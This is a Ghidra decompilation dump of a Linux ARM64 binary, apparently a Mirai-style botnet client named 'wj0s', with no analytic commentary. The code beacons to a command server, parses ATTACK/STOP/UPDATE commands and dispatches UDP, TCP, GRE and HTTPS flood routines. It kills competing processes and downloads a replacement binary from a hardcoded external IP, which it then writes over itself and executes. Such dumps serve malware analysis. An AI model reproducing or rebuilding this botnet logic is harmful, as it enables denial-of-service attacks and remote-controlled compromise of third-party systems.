/*
 * Decompilato con Ghidra 11.4.3
 * Programma: wj0s_arm64
 * Architettura: AARCH64:LE:64:v8A
 * Filtro funzioni: .*
 */

// Selezione automatica: 142 di 1714 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- FUN_004004e0 @ 004004e0 ----

void FUN_004004e0(int param_1,long *param_2)

{
  int iVar1;
  undefined4 uVar2;
  uint uVar3;
  int iVar4;
  undefined8 uVar5;
  ulong uVar6;
  long lVar7;
  long lVar8;
  long lVar9;
  undefined1 *puVar10;
  undefined4 *puVar11;
  ulong uVar12;
  int *piVar13;
  undefined4 *puVar14;
  long local_1bb8;
  int local_1bac;
  uint local_1b80;
  undefined4 local_1b7c;
  undefined4 local_1b78;
  uint local_1b74;
  undefined1 auStack_1b70 [16];
  undefined8 local_1b60;
  undefined8 uStack_1b58;
  undefined4 local_1b50;
  int iStack_1b4c;
  undefined8 local_1b48;
  code *local_1b40;
  undefined8 auStack_1b38 [16];
  undefined4 local_1ab8;
  undefined8 local_1aa8;
  undefined8 uStack_1aa0;
  undefined8 local_1a98;
  undefined8 uStack_1a90;
  undefined1 auStack_1a88 [64];
  undefined1 auStack_1a48 [64];
  undefined1 auStack_1a08 [128];
  undefined1 auStack_1988 [256];
  undefined1 auStack_1888 [184];
  undefined8 local_17d0;
  undefined1 auStack_1788 [5];
  undefined1 auStack_1783 [2];
  undefined1 auStack_1781 [249];
  undefined1 auStack_1688 [512];
  undefined1 auStack_1488 [512];
  undefined8 local_1288;
  undefined8 uStack_1280;
  undefined8 local_1278;
  undefined8 uStack_1270;
  undefined4 local_1068;
  undefined1 local_1064;
  long local_68;
  
  local_17d0 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  FUN_00417088(PTR_DAT_0051fb38,0);
  if ((0 < param_1) && (*param_2 != 0)) {
    FUN_00413d64();
  }
  FUN_00413da0();
  FUN_0041e300(0xd,1);
  thunk_FUN_00400290(auStack_1b38,0,0x90);
  local_1b40 = FUN_00401314;
  local_1ab8 = 0x10000000;
  FUN_0041e440(0xb,&local_1b40,0);
  FUN_0041e440(6,&local_1b40,0);
  FUN_0041e440(7,&local_1b40,0);
  FUN_0041e440(8,&local_1b40,0);
  FUN_0041e440(4,&local_1b40,0);
  iVar1 = FUN_00441480();
  if (iVar1 < 0) {
LAB_00400ff4:
    uVar5 = 1;
  }
  else {
    if (iVar1 == 0) {
      iVar1 = FUN_004422c0();
      if ((iVar1 < 0) || (iVar1 = FUN_00441480(), iVar1 < 0)) goto LAB_00400ff4;
      if (iVar1 == 0) {
        FUN_00443c80();
        iVar1 = FUN_00443600(&DAT_004badfb);
        if (iVar1 < 0) goto LAB_00400ff4;
        uVar6 = FUN_00443920("/dev/null",2);
        uVar12 = uVar6 & 0xffffffff;
        if (-1 < (int)uVar6) {
          FUN_004436c0(uVar6,0);
          FUN_004436c0(uVar12,1);
          FUN_004436c0(uVar12,2);
          if (2 < (int)uVar6) {
            FUN_00443680(uVar12);
          }
        }
        FUN_0041e300(0x11,1);
        FUN_00416188();
        DAT_00520030 = FUN_004042dc(0xffffbbe6);
        if (-1 < DAT_00520030) {
          FUN_004419c0();
          FUN_00416250();
          iVar1 = FUN_00416438();
          if (iVar1 == 0) {
            FUN_00403058(auStack_1a88,0x40);
            lVar7 = FUN_00442d80(0x54);
            if (lVar7 < 1) {
              lVar7 = 1;
            }
            lVar8 = FUN_00442d80(0x55);
            lVar9 = FUN_00442d80(0x1e);
            uVar2 = (undefined4)((ulong)(lVar8 * lVar9) >> 0x14);
            if (lVar8 < 1 || lVar9 < 1) {
              uVar2 = 0;
            }
            FUN_004467a0(auStack_1988,0x100,2,0x100,"HELLO|%s|%ld|%u|%u",auStack_1a88,lVar7,uVar2,
                         100);
            FUN_00404460(auStack_1b70,0);
            do {
              while( true ) {
                FUN_00401280(auStack_1888);
                iVar1 = FUN_0040309c();
                thunk_FUN_00400290(auStack_1888,0,0x100);
                if (iVar1 != 0) break;
LAB_00400750:
                FUN_0040447c(auStack_1b70,0);
              }
              uVar6 = FUN_00446400(2,1,0);
              uVar12 = uVar6 & 0xffffffff;
              if ((int)uVar6 < 0) goto LAB_00400750;
              local_1b50 = 0x6f1a0002;
              local_1b48 = 0;
              iStack_1b4c = iVar1;
              iVar1 = FUN_00446180(uVar6,&local_1b50,0x10);
              if (iVar1 < 0) {
                FUN_00443680(uVar12);
                goto LAB_00400750;
              }
              FUN_00404538(auStack_1b70);
              uVar2 = thunk_FUN_00400290(auStack_1988);
              iVar1 = FUN_00402478(uVar12,auStack_1988,uVar2);
              if (-1 < iVar1) {
                local_1b80 = 0;
                iVar1 = FUN_00402508(uVar12,auStack_1788,0xff,&local_1b80);
                if (-1 < iVar1) {
                  auStack_1788[local_1b80] = 0;
                  iVar1 = FUN_0043c380(auStack_1788,"DUPLICATE");
                  if (iVar1 != 0) goto LAB_00400830;
                  FUN_00443680(uVar12);
                  while( true ) {
                    FUN_00440ac0(0);
LAB_00400830:
                    iVar1 = FUN_0043c380(auStack_1788,&DAT_004baab7);
                    if (iVar1 != 0) break;
                    if (DAT_00521cc8 == 0) {
                      DAT_00521cc8 = 1;
                      iVar1 = FUN_00441480();
                      if (0 < iVar1 || iVar1 == -1) goto LAB_00400894;
                      if (-1 < DAT_00520030) {
                        FUN_00443680();
                        DAT_00520030 = -1;
                      }
                      FUN_004162ac();
                      FUN_00414960();
                      FUN_00414cfc();
                      FUN_00417060();
                      FUN_00409350();
                    }
                    else {
LAB_00400894:
                      uVar3 = FUN_004043c4();
                      local_1bac = (uVar3 & 0xf) + 10;
                      local_1bb8 = 0;
LAB_004008b0:
                      do {
                        lVar7 = FUN_004405a0(0);
                        if ((long)local_1bac <= lVar7 - local_1bb8) {
                          local_1068 = DAT_004bab96;
                          local_1064 = DAT_004bab9a;
                          iVar1 = FUN_00402478(uVar12,&local_1068,4);
                          if (iVar1 < 0) goto LAB_004007c8;
                          uVar3 = FUN_004043c4();
                          local_1bac = (uVar3 & 0xf) + 10;
                          local_1bb8 = lVar7;
                        }
                        local_1b60 = 1;
                        uStack_1b58 = 0;
                        FUN_004463a0(uVar12,1,0x14,&local_1b60,0x10);
                        iVar1 = FUN_00402508(uVar12,auStack_1788,0xff,&local_1b80);
                      } while ((iVar1 != 0) || (local_1b80 == 0));
                      auStack_1788[local_1b80] = 0;
                      uVar3 = FUN_0043c664(auStack_1788,"ATTACK|",7);
                      uVar6 = (ulong)uVar3;
                      if (uVar3 != 0) {
                        iVar1 = FUN_0043c664(auStack_1788,"STOP|",5);
                        if (iVar1 == 0) {
                          iVar4 = FUN_0041e860(auStack_1783);
                          piVar13 = &DAT_00521ccc;
                          iVar1 = 0x40;
                          do {
                            if ((0 < piVar13[1]) && ((iVar4 == 0 || (*piVar13 == iVar4)))) {
                              FUN_0041e740(piVar13[1],9);
                              *piVar13 = 0;
                              piVar13[1] = 0;
                            }
                            piVar13 = piVar13 + 2;
                            iVar1 = iVar1 + -1;
                          } while (iVar1 != 0);
                        }
                        else {
                          iVar1 = FUN_0043c380(auStack_1788,"UPDATE");
                          if (iVar1 == 0) {
                            puVar14 = &DAT_00521ccc;
                            iVar1 = 0;
                            do {
                              if (0 < (int)puVar14[1]) {
                                FUN_0041e740(puVar14[1],9);
                                *puVar14 = 0;
                                puVar14[1] = 0;
                              }
                              iVar1 = iVar1 + 1;
                              puVar14 = puVar14 + 2;
                            } while (iVar1 != 0x40);
                            thunk_FUN_00400290(auStack_1a08,0,0x80);
                            FUN_00401280(auStack_1a08);
                            local_1aa8 = 0;
                            uStack_1aa0 = 0;
                            local_1a98 = 0;
                            uStack_1a90 = 0;
                            FUN_00403058(&local_1aa8,0x20);
                            thunk_FUN_00400290(auStack_1688,0,0x200);
                            lVar7 = FUN_00443ae0("/proc/self/exe",auStack_1688,0x1ff);
                            if (0 < lVar7) {
                              auStack_1688[lVar7] = 0;
                            }
                            puVar10 = (undefined1 *)FUN_00402e34(&local_1aa8);
                            lVar7 = FUN_0043cec0(auStack_1688,"bot_debug");
                            if (lVar7 != 0) {
                              FUN_004467a0(auStack_1a48,0x40,2,0x40,"%s_debug",puVar10);
                              puVar10 = auStack_1a48;
                            }
                            iVar1 = FUN_00403d70(puVar10,"/tmp/.wj0s_update");
                            if ((0 < iVar1) ||
                               (iVar1 = FUN_0040362c(auStack_1a08,0xe34,puVar10,"/tmp/.wj0s_update")
                               , 0 < iVar1)) {
                              iVar1 = FUN_00403cb0("/tmp/.wj0s_update");
                              if (iVar1 != 0) {
                                FUN_00443680(uVar12);
                                FUN_00414cc4();
                                FUN_00414f0c();
                                thunk_FUN_00400290(auStack_1488,0,0x200);
                                lVar7 = FUN_00443ae0("/proc/self/exe",auStack_1488,0x1ff);
                                if (0 < lVar7) {
                                  auStack_1488[lVar7] = (code)0x0;
                                  uVar6 = FUN_00443920(auStack_1488,0);
                                  if ((int)uVar6 != -1) {
                                    local_1b74 = 0;
                                    iVar1 = FUN_00444d40(uVar6,0x80086601,&local_1b74);
                                    if (iVar1 == 0) {
                                      local_1b74 = local_1b74 & 0xffffffcf;
                                      FUN_00444d40(uVar6 & 0xffffffff,0x40086602,&local_1b74);
                                    }
                                    FUN_00443680(uVar6 & 0xffffffff);
                                  }
                                  FUN_004467a0(&local_1288,0x21c,2,0x21c,"%s.bak",auStack_1488);
                                  FUN_0041fe60(auStack_1488,&local_1288);
                                  uVar3 = FUN_00443920("/tmp/.wj0s_update",0);
                                  uVar6 = FUN_00443920(auStack_1488,0x241,0x1ed);
                                  if ((int)((uint)uVar6 | uVar3) < 0) {
                                    if ((int)uVar3 < 0) {
                                      if (-1 < (int)(uint)uVar6) goto LAB_00400fc4;
                                    }
                                    else {
                                      uVar6 = (ulong)uVar3;
LAB_00400fc4:
                                      FUN_00443680(uVar6);
                                    }
                                    FUN_0041fe60(&local_1288,auStack_1488);
                                    FUN_00443ca0("/tmp/.wj0s_update");
                                  }
                                  else {
                                    while (lVar7 = FUN_00443aa0(uVar3,&local_1068,0x1000), 0 < lVar7
                                          ) {
                                      FUN_00443dc0(uVar6 & 0xffffffff,&local_1068,lVar7);
                                    }
                                    FUN_00443680(uVar3);
                                    FUN_00443680(uVar6 & 0xffffffff);
                                    FUN_00443ca0("/tmp/.wj0s_update");
                                    FUN_00443ca0(&local_1288);
                                    auStack_1b38[0] = 0;
                                    local_1b40 = (code *)auStack_1488;
                                    if (-1 < DAT_00520030) {
                                      FUN_00443680();
                                    }
                                    FUN_00440f20(auStack_1488,&local_1b40);
                                  }
                                }
                                break;
                              }
                              FUN_00443ca0("/tmp/.wj0s_update");
                            }
                          }
                        }
                        goto LAB_004008b0;
                      }
                      local_1288 = 0;
                      uStack_1280 = 0;
                      local_1278 = 0;
                      uStack_1270 = 0;
                      thunk_FUN_00400290(&local_1068,0,0x100);
                      local_1b7c = 0;
                      local_1b78 = 0;
                      local_1b74 = 0;
                      iVar1 = FUN_0041fd40(auStack_1781,"%31[^|]|%255[^|]|%d|%d|%d",&local_1288,
                                           &local_1068,&local_1b7c,&local_1b78,&local_1b74);
                      if (iVar1 < 4) goto LAB_004008b0;
                      puVar14 = &DAT_00521ccc;
                      iVar1 = 0x40;
                      puVar11 = puVar14;
                      do {
                        if (0 < (int)puVar11[1]) {
                          iVar4 = FUN_0041e740(puVar11[1],0);
                          if (iVar4 == 0) {
                            uVar6 = 1;
                          }
                          else {
                            *puVar11 = 0;
                            puVar11[1] = 0;
                          }
                        }
                        puVar11 = puVar11 + 2;
                        iVar1 = iVar1 + -1;
                      } while (iVar1 != 0);
                      if ((int)uVar6 != 0) goto LAB_004008b0;
                      iVar1 = FUN_00441480();
                      if (iVar1 != 0) {
                        if ((0 < iVar1) && (0 < (int)local_1b74)) {
                          do {
                            if (puVar14[1] == 0) {
                              *(uint *)((long)&DAT_00521ccc +
                                       (-(uVar6 >> 0x1f) & 0xfffffff800000000 | uVar6 << 3)) =
                                   local_1b74;
                              (&DAT_00521cd0)[(long)(int)uVar6 * 2] = iVar1;
                              break;
                            }
                            uVar3 = (int)uVar6 + 1;
                            uVar6 = (ulong)uVar3;
                            puVar14 = puVar14 + 2;
                          } while (uVar3 != 0x40);
                        }
                        goto LAB_004008b0;
                      }
                      if (-1 < DAT_00520030) {
                        FUN_00443680();
                        DAT_00520030 = -1;
                      }
                      uVar12 = FUN_0040844c(&local_1068);
                      uVar12 = uVar12 & 0xffffffff;
                      iVar1 = FUN_0043c380(&local_1288,"udpflood");
                      if (iVar1 == 0) {
                        FUN_00408520(uVar12,(undefined2)local_1b7c,local_1b78);
                      }
                      else {
                        iVar1 = FUN_0043c380(&local_1288,"udpplain");
                        if (iVar1 == 0) {
                          FUN_0040860c(uVar12,(undefined2)local_1b7c,local_1b78);
                        }
                        else {
                          iVar1 = FUN_0043c380(&local_1288,"udpbypass");
                          if (iVar1 == 0) {
                            FUN_004086f8(uVar12,(undefined2)local_1b7c,local_1b78);
                          }
                          else {
                            iVar1 = FUN_0043c380(&local_1288,&DAT_004baaf8);
                            if (iVar1 == 0) {
                              FUN_004087e8(uVar12,(undefined2)local_1b7c,local_1b78);
                            }
                            else {
                              iVar1 = FUN_0043c380(&local_1288,&DAT_004baafc);
                              if (iVar1 == 0) {
                                FUN_00408b98(uVar12,(undefined2)local_1b7c,local_1b78);
                              }
                              else {
                                iVar1 = FUN_0043c380(&local_1288,"greip");
                                if (iVar1 == 0) {
                                  FUN_00408c84(uVar12,(undefined2)local_1b7c,local_1b78);
                                }
                                else {
                                  iVar1 = FUN_0043c380(&local_1288,"tcpflood");
                                  if (iVar1 == 0) {
                                    FUN_004088d4(uVar12,(undefined2)local_1b7c,local_1b78);
                                  }
                                  else {
                                    iVar1 = FUN_0043c380(&local_1288,"tcpstorm");
                                    if (iVar1 == 0) {
                                      FUN_004089c0(uVar12,(undefined2)local_1b7c,local_1b78);
                                    }
                                    else {
                                      iVar1 = FUN_0043c380(&local_1288,"tcpbypass");
                                      if (iVar1 == 0) {
                                        FUN_00408aac(uVar12,(undefined2)local_1b7c,local_1b78);
                                      }
                                      else {
                                        iVar1 = FUN_0043c380(&local_1288,"httpskill");
                                        if (iVar1 == 0) {
                                          FUN_00408d70(&local_1068,(undefined2)local_1b7c,local_1b78
                                                      );
                                        }
                                        else {
                                          iVar1 = FUN_0043c380(&local_1288,"httpspost");
                                          if (iVar1 == 0) {
                                            FUN_00408d78(&local_1068,(undefined2)local_1b7c,
                                                         local_1b78);
                                          }
                                          else {
                                            iVar1 = FUN_0043c380(&local_1288,"httpsbypass");
                                            if (iVar1 == 0) {
                                              FUN_00408d80(&local_1068,(undefined2)local_1b7c,
                                                           local_1b78);
                                            }
                                            else {
                                              iVar1 = FUN_0043c380(&local_1288,&DAT_004bab43);
                                              if ((iVar1 == 0) ||
                                                 (iVar1 = FUN_0043c380(&local_1288,"discord"),
                                                 iVar1 == 0)) {
                                                FUN_0040402c(&local_1288,&local_1068,
                                                             (undefined2)local_1b7c,local_1b78);
                                              }
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
LAB_004007c8:
              FUN_00443680(uVar12);
              FUN_004422e0(5);
            } while( true );
          }
        }
      }
    }
    uVar5 = 0;
  }
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(uVar5,PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- entry @ 00401100 ----

void entry(undefined8 param_1)

{
  undefined8 in_stack_00000000;
  
  FUN_0041dc84(&DAT_00401134,in_stack_00000000,&stack0x00000008,0,0,param_1);
  FUN_00400300();
}

// ---- FUN_004015dc @ 004015dc ----

void FUN_004015dc(undefined8 param_1,undefined8 param_2)

{
  ulong uVar1;
  
  uVar1 = FUN_00443920("/dev/urandom",0);
  if (-1 < (int)uVar1) {
    FUN_00443aa0(uVar1,param_1,param_2);
    FUN_00443680(uVar1 & 0xffffffff);
    return;
  }
  return;
}

// ---- FUN_00401c2c @ 00401c2c ----

void FUN_00401c2c(byte *param_1,long param_2,long param_3)

{
  byte *pbVar1;
  byte *pbVar2;
  uint uVar3;
  ulong uVar4;
  ulong uVar5;
  ulong *puVar6;
  undefined8 uVar7;
  undefined8 extraout_x1;
  long lVar8;
  uint uVar9;
  long lVar10;
  int extraout_w8;
  int iVar11;
  long alStack_508 [15];
  ulong local_490;
  undefined8 local_488;
  undefined1 auStack_480 [120];
  undefined1 auStack_408 [128];
  undefined1 auStack_388 [128];
  undefined8 local_308;
  undefined1 auStack_300 [120];
  undefined1 auStack_288 [128];
  undefined1 auStack_208 [128];
  ulong local_188 [13];
  undefined8 local_120;
  ulong local_118;
  ulong local_110;
  long local_108 [15];
  long local_90;
  byte local_88 [4];
  byte bStack_84;
  byte bStack_83;
  byte bStack_82;
  byte bStack_81;
  byte bStack_80;
  byte bStack_7f;
  byte bStack_7e;
  byte bStack_7d;
  byte bStack_7c;
  byte bStack_7b;
  byte bStack_7a;
  byte bStack_79;
  undefined8 uStack_78;
  ulong uStack_70;
  long local_68;
  
  local_120 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  local_88[1] = param_1[1];
  local_88[2] = param_1[2];
  local_88[3] = param_1[3];
  bStack_84 = param_1[4];
  bStack_83 = param_1[5];
  bStack_82 = param_1[6];
  bStack_81 = param_1[7];
  bStack_80 = param_1[8];
  bStack_7f = param_1[9];
  bStack_7e = param_1[10];
  bStack_7d = param_1[0xb];
  bStack_7c = param_1[0xc];
  bStack_7b = param_1[0xd];
  bStack_7a = param_1[0xe];
  bStack_79 = param_1[0xf];
  uStack_78 = *(undefined8 *)(param_1 + 0x10);
  local_88[0] = *param_1 & 0xf8;
  uStack_70 = *(ulong *)(param_1 + 0x18) & 0x7fffffffffffffff | 0x4000000000000000;
  uVar5 = 0;
  do {
    pbVar1 = (byte *)(param_3 + 1 + uVar5);
    uVar4 = uVar5 & 0xffffffff;
    pbVar2 = (byte *)(param_3 + uVar5);
    uVar5 = uVar5 + 2;
    *(ulong *)((long)alStack_508 + uVar4 * 4) = (ulong)*pbVar2 + (ulong)*pbVar1 * 0x100;
  } while (uVar5 != 0x20);
  local_490 = local_490 & 0x7fff;
  thunk_FUN_00400290(auStack_408,alStack_508,0x80);
  thunk_FUN_00400290(auStack_388,0,0x80);
  thunk_FUN_00400290(auStack_480,0,0x78);
  thunk_FUN_00400290(auStack_300,0,0x78);
  uVar9 = 0xfe;
  local_488 = 1;
  local_308 = 1;
  do {
    uVar3 = (int)(uint)local_88[(int)uVar9 >> 3] >> (uVar9 & 7);
    FUN_0040145c(&local_488,auStack_408,uVar3 & 1);
    FUN_0040145c(auStack_388,&local_308,uVar3 & 1);
    FUN_004014a0(auStack_288,&local_488,auStack_388);
    FUN_004014c4(&local_488);
    FUN_004014a0(auStack_388,auStack_408,&local_308);
    FUN_004014c4(auStack_408);
    FUN_004014e8(&local_308,auStack_288,auStack_288);
    FUN_004014e8(auStack_208,&local_488,&local_488);
    FUN_004014e8(&local_488,auStack_388,&local_488);
    FUN_004014e8(auStack_388,auStack_408,auStack_288);
    FUN_004014a0(auStack_288,&local_488,auStack_388);
    FUN_004014c4(&local_488);
    FUN_004014e8(auStack_408,extraout_x1,&local_488);
    FUN_004014c4(auStack_388,&local_308,auStack_208);
    FUN_004014e8(&local_488,auStack_388,&DAT_004d7328);
    FUN_004014a0(&local_488,&local_488,&local_308);
    FUN_004014e8(auStack_388,auStack_388,&local_488);
    FUN_004014e8(&local_488,&local_308,auStack_208);
    FUN_004014e8(&local_308,auStack_408,alStack_508);
    FUN_004014e8(auStack_408,auStack_288,auStack_288);
    FUN_0040145c(&local_488,auStack_408,uVar3 & 1);
    FUN_0040145c(auStack_388,&local_308,uVar3 & 1);
    uVar9 = uVar9 - 1;
  } while (uVar9 != 0xffffffff);
  iVar11 = 0xfd;
  thunk_FUN_00400290(local_108,auStack_388,0x80);
  do {
    for (; FUN_004014e8(local_108,local_108,local_108), iVar11 == 2 || iVar11 == 4;
        iVar11 = iVar11 + -1) {
    }
    iVar11 = iVar11 + -1;
    FUN_004014e8(local_108,local_108,auStack_388);
  } while (iVar11 != -1);
  thunk_FUN_00400290(auStack_388,local_108,0x80);
  FUN_004014e8(&local_488,&local_488,auStack_388);
  thunk_FUN_00400290(local_108,&local_488,0x80);
  FUN_00401400(2,local_108);
  FUN_00401400();
  FUN_00401400();
  do {
    lVar10 = 1;
    local_188[0] = local_108[0] - 0xffed;
    puVar6 = local_188;
    do {
      lVar8 = local_108[lVar10];
      lVar10 = lVar10 + 1;
      uVar5 = *puVar6;
      *puVar6 = uVar5 & 0xffff;
      puVar6[1] = (lVar8 + -0xffff) - (uVar5 >> 0x10 & 1);
      puVar6 = puVar6 + 1;
    } while (lVar10 != 0xf);
    uVar5 = (local_90 + -0x7fff) - (local_118 >> 0x10 & 1);
    local_118 = local_118 & 0xffff;
    local_110 = uVar5 & 0xffff;
    FUN_0040145c(local_108,local_188,(uint)(uVar5 >> 0x10) & 1 ^ 1);
  } while (extraout_w8 != 1);
  uVar5 = 0;
  do {
    uVar7 = *(undefined8 *)((long)local_108 + (uVar5 & 0xffffffff) * 4);
    *(char *)(param_2 + uVar5) = (char)uVar7;
    *(char *)(param_2 + 1 + uVar5) = (char)((ulong)uVar7 >> 8);
    uVar5 = uVar5 + 2;
  } while (uVar5 != 0x20);
  FUN_00401370(local_88);
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_004025a0 @ 004025a0 ----

void FUN_004025a0(undefined2 param_1)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  long lVar6;
  int local_41c;
  undefined1 auStack_418 [16];
  undefined8 local_408;
  undefined8 uStack_400;
  undefined8 uStack_3f8;
  undefined8 uStack_3f0;
  undefined8 local_3e8;
  undefined8 uStack_3e0;
  undefined8 uStack_3d8;
  undefined8 uStack_3d0;
  undefined1 auStack_3c8 [64];
  undefined1 auStack_388 [64];
  undefined1 auStack_348 [96];
  undefined1 auStack_2e8 [128];
  undefined1 auStack_268 [512];
  long local_68;
  
  local_68 = *(long *)PTR_DAT_0051fb38;
  lVar3 = FUN_0042a620("/proc/net/udp","r");
  if (lVar3 != 0) {
    FUN_004467a0(auStack_418,0x10,2,0x10,":%04X",param_1);
    lVar4 = FUN_0042a260(auStack_268,0x200,lVar3);
    if (lVar4 != 0) {
      while (lVar4 = FUN_0042a260(auStack_268,0x200,lVar3), lVar4 != 0) {
        local_408 = 0;
        uStack_400 = 0;
        uStack_3f8 = 0;
        uStack_3f0 = 0;
        local_3e8 = 0;
        uStack_3e0 = 0;
        uStack_3d8 = 0;
        uStack_3d0 = 0;
        local_41c = 0;
        iVar1 = FUN_0041fd40(auStack_268," %*d: %63s %*s %*s %*s %*s %*s %*u %*u %u",&local_408,
                             &local_41c);
        if (((iVar1 == 2) && (lVar4 = FUN_0043cec0(&local_408,auStack_418), lVar4 != 0)) &&
           (local_41c != 0)) {
          FUN_004467a0(auStack_3c8,0x40,2,0x40,"socket:[%u]");
          lVar4 = FUN_0044088c("/proc");
          if (lVar4 != 0) {
            while (lVar5 = FUN_004409a0(lVar4), lVar5 != 0) {
              if ((byte)(*(char *)(lVar5 + 0x13) - 0x30U) < 10) {
                iVar1 = FUN_0041e860(lVar5 + 0x13);
                if ((1 < iVar1) && (iVar2 = FUN_004419c0(), iVar2 != iVar1)) {
                  FUN_004467a0(auStack_388,0x40,2,0x40,"/proc/%d/fd",iVar1);
                  lVar5 = FUN_0044088c(auStack_388);
                  if (lVar5 != 0) {
                    do {
                      do {
                        do {
                          lVar6 = FUN_004409a0(lVar5);
                          if (lVar6 == 0) goto LAB_004027e8;
                        } while (*(char *)(lVar6 + 0x13) == '.');
                        FUN_004467a0(auStack_348,0x60,2,0x60,"%s/%s",auStack_388,lVar6 + 0x13);
                        lVar6 = FUN_00443ae0(auStack_348,auStack_2e8,0x7f);
                      } while (lVar6 < 1);
                      auStack_2e8[lVar6] = 0;
                      iVar2 = FUN_0043c380(auStack_2e8,auStack_3c8);
                    } while (iVar2 != 0);
                    FUN_0041e740(iVar1,9);
LAB_004027e8:
                    FUN_004406e0(lVar5);
                  }
                }
              }
            }
            FUN_004406e0(lVar4);
          }
        }
      }
    }
    FUN_00429f80(lVar3);
  }
  if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
    return;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_00402e34 @ 00402e34 ----

char * FUN_00402e34(long param_1)

{
  undefined4 uVar1;
  int iVar2;
  
  if (param_1 == 0) {
    return "wj0s.x86_64";
  }
  uVar1 = FUN_00402974();
  iVar2 = FUN_00402d08(param_1,uVar1,&DAT_004bac6e);
  if ((iVar2 == -1) && (iVar2 = FUN_00402d08(param_1,uVar1,"amd64"), iVar2 == -1)) {
    iVar2 = FUN_00402d08(param_1,uVar1,&DAT_004bac32);
    if ((iVar2 != -1) ||
       ((iVar2 = FUN_00402d08(param_1,uVar1,&DAT_004bac7b), iVar2 != -1 ||
        (iVar2 = FUN_00402d08(param_1,uVar1,&DAT_004bac80), iVar2 != -1)))) {
      return "wj0s.i686";
    }
    iVar2 = FUN_00402d08(param_1,uVar1,"aarch64");
    if ((iVar2 != -1) || (iVar2 = FUN_00402d08(param_1,uVar1,"arm64"), iVar2 != -1)) {
      return "wj0s.arm64";
    }
    iVar2 = FUN_00402d08(param_1,uVar1,"armv7");
    if (iVar2 != -1) {
      return "wj0s.arm7";
    }
    iVar2 = FUN_00402d08(param_1,uVar1,&DAT_004bac4f);
    if (iVar2 != -1) {
      return "wj0s.arm";
    }
    iVar2 = FUN_00402d08(param_1,uVar1,"mipsel");
    if (iVar2 != -1) {
      return "wj0s.mipsel";
    }
    iVar2 = FUN_00402d08(param_1,uVar1,&DAT_004bac64);
    if (iVar2 != -1) {
      return "wj0s.mips";
    }
    iVar2 = FUN_00402d08(param_1,uVar1,&DAT_004bac3c);
    if ((iVar2 != -1) || (iVar2 = FUN_00402d08(param_1,uVar1,"powerpc"), iVar2 != -1)) {
      return "wj0s.ppc";
    }
    iVar2 = FUN_00402d08(param_1,uVar1,&DAT_004bac29);
    if (iVar2 != -1) {
      return "wj0s.sh4";
    }
  }
  return "wj0s.x86_64";
}

// ---- FUN_0040341c @ 0040341c ----

int FUN_0040341c(undefined8 param_1,uint param_2,undefined8 param_3,undefined8 param_4)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined2 local_1268;
  ushort local_1266;
  int local_1264;
  undefined1 auStack_1258 [512];
  undefined1 auStack_1058 [488];
  undefined8 local_e70;
  long local_58;
  
  local_e70 = 0;
  local_58 = *(long *)PTR_DAT_0051fb38;
  iVar2 = FUN_00446400(2,1,0);
  if (-1 < iVar2) {
    FUN_00402b9c(&local_1268,0x10);
    local_1268 = 2;
    local_1266 = (ushort)(param_2 >> 8) & 0xff | (ushort)((param_2 & 0xff00ff) << 8);
    iVar3 = FUN_00446bc0(param_1);
    if (((iVar3 != -1) || (iVar3 = FUN_0040309c(param_1), iVar3 != 0)) &&
       (local_1264 = iVar3, iVar3 = FUN_00446180(iVar2,&local_1268,0x10), -1 < iVar3)) {
      iVar3 = FUN_004467a0(auStack_1258,0x200,2,0x200,
                           "GET /%s HTTP/1.1\r\nHost: %s:%d\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n"
                           ,param_3,param_1,param_2);
      FUN_00446320(iVar2,auStack_1258,(long)iVar3,0);
      iVar3 = FUN_00443920(param_4,0x241,0x1ed);
      if (-1 < iVar3) {
        iVar7 = 0;
        bVar1 = false;
        while (iVar4 = FUN_004462e0(iVar2,auStack_1058,0x1000,0), 0 < iVar4) {
          if (bVar1) {
            iVar7 = iVar7 + iVar4;
            FUN_00443dc0(iVar3,auStack_1058,(long)iVar4);
          }
          else {
            iVar6 = 4;
            iVar5 = FUN_00402cb8(auStack_1058,iVar4,"\r\n\r\n");
            if (iVar5 != -1) {
              iVar4 = iVar4 - (iVar5 + iVar6);
              if (0 < iVar4) {
                iVar7 = iVar7 + iVar4;
                FUN_00443dc0(iVar3,auStack_1058 + (iVar5 + iVar6),(long)iVar4);
              }
              bVar1 = true;
            }
          }
        }
        FUN_00443680(iVar3);
        FUN_00443680(iVar2);
        if ((bool)(0 < iVar7 & bVar1)) goto LAB_004034c0;
        goto LAB_004034bc;
      }
    }
    FUN_00443680(iVar2);
  }
LAB_004034bc:
  iVar7 = -1;
LAB_004034c0:
  if (local_58 - *(long *)PTR_DAT_0051fb38 == 0) {
    return iVar7;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_00403d70 @ 00403d70 ----

void FUN_00403d70(char *param_1,char *param_2)

{
  int iVar1;
  undefined8 uVar2;
  long *plVar3;
  long *plVar4;
  long local_3d0 [4];
  undefined1 *local_3b0;
  undefined *puStack_3a8;
  undefined *local_3a0;
  char *local_398;
  char *local_390;
  char *local_388;
  char *local_380;
  char *local_378;
  undefined8 uStack_370;
  char acStack_368 [256];
  undefined1 auStack_268 [512];
  long local_68;
  
  plVar4 = local_3d0;
  plVar3 = local_3d0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  if (param_1 != (char *)0x0 && param_2 != (char *)0x0) {
    iVar1 = FUN_0040341c("217.216.234.216",9999,param_1,param_2);
    if ((0 < iVar1) && (iVar1 = FUN_00403cb0(param_2), iVar1 != 0)) {
